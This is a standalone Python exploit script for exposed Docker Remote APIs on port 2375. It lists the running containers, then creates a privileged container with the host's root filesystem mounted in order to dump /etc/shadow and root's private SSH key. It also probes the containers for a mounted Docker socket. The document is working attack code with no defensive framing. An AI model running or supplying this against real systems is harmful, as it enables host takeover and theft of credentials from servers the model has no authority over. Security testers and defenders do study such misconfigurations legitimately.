#!/usr/bin/env python3
"""Docker 2375 exploitation - get host access"""
import os
import json, urllib.request, time, os, base64

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")

def api(method, path, data=None):
    req = urllib.request.Request(f"{BASE}{path}", method=method)
    if data is not None:
        body = json.dumps(data)
        req.data = body.encode()
        req.add_header("Content-Type", "application/json")
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, timeout=10) as r:
                return r.read()
        except urllib.error.HTTPError as e:
            err = e.read()[:300]
            return f"HTTPERR:{e.code}:{err}".encode()
        except Exception as e:
            if attempt < 2: time.sleep(1)
            else: return str(e).encode()

def exec_cmd(container_id, cmd):
    """Execute command in container and get output"""
    create = api("POST", f"/containers/{container_id}/exec", {
        "Cmd": cmd, "AttachStdout": True, "AttachStderr": True
    })
    try:
        eid = json.loads(create)["Id"]
    except:
        return create.decode("utf-8","replace")
    time.sleep(0.3)
    sock = json.dumps({"Detach": False, "Tty": False}).encode()
    req = urllib.request.Request(f"{BASE}/exec/{eid}/start", data=sock, method="POST")
    req.add_header("Content-Type", "application/json")
    try:
        raw = urllib.request.urlopen(req, timeout=10).read()
    except urllib.error.HTTPError as e:
        return f"START_ERR:{e.code}"
    out = []
    while len(raw) > 8:
        pl = int.from_bytes(raw[4:8], "big")
        out.append(raw[8:8+pl].decode("utf-8", "replace"))
        raw = raw[8+pl:]
    return "".join(out)

# 1. List containers
print("=== RUNNING CONTAINERS ===")
containers = json.loads(api("GET", "/containers/json"))
for c in containers:
    print(f"  {c['Id'][:12]} {c['Image']}")

# 2. Try to mount host root filesystem via API
# Create a new container with host mount
print("\n=== ATTEMPT: Create privilege container with host root mount ===")
host_mount_config = {
    "Image": "nginx:alpine",
    "Cmd": ["/bin/sh", "-c", "cat /host/etc/shadow 2>/dev/null; echo '---'; cat /host/root/.ssh/id_rsa 2>/dev/null; echo '---'; ls /host/root/ 2>/dev/null"],
    "Binds": ["/:/host:ro"],
    "HostConfig": {
        "Binds": ["/:/host:ro"],
        "Privileged": True
    }
}
try:
    new_c = json.loads(api("POST", "/containers/create", host_mount_config))
    new_id = new_c.get("Id", "")
    if new_id and len(new_id) > 10:
        print(f"Created container: {new_id[:12]}")
        # Start it
        api("POST", f"/containers/{new_id}/start")
        time.sleep(2)
        # Get output
        api("POST", f"/containers/{new_id}/wait")
        logs = api("GET", f"/containers/{new_id}/logs?stdout=1&stderr=1")
        print(f"=== OUTPUT ===")
        if isinstance(logs, bytes):
            text = logs.decode("utf-8","replace")
            # Strip Docker log headers
            lines = []
            for line in text.split("\n"):
                if len(line) > 8:
                    lines.append(line[8:])
                else:
                    lines.append(line)
            print("\n".join(lines)[:2000])
        # Clean up
        api("DELETE", f"/containers/{new_id}?force=true")
        print("\n[Container cleaned up]")
    else:
        print(f"Container create failed: {new_c}")
except Exception as e:
    print(f"Mount attempt failed: {e}")

# 3. If mount didn't work, try any container with Docker socket
print("\n=== Searching for Docker-in-Docker containers ===")
for c in containers:
    out = exec_cmd(c["Id"], ["ls", "-la", "/var/run/"])
    if "docker.sock" in out:
        print(f"  {c['Id'][:12]} has Docker socket!")

# 4. Check if we can list images with SSH keys
print("\n=== Images available ===")
imgs = json.loads(api("GET", "/images/json"))
for i in imgs:
    tags = i.get("RepoTags", ["<none>"]) if i.get("RepoTags") else ["<none>"]
    print(f"  {tags[0]}")
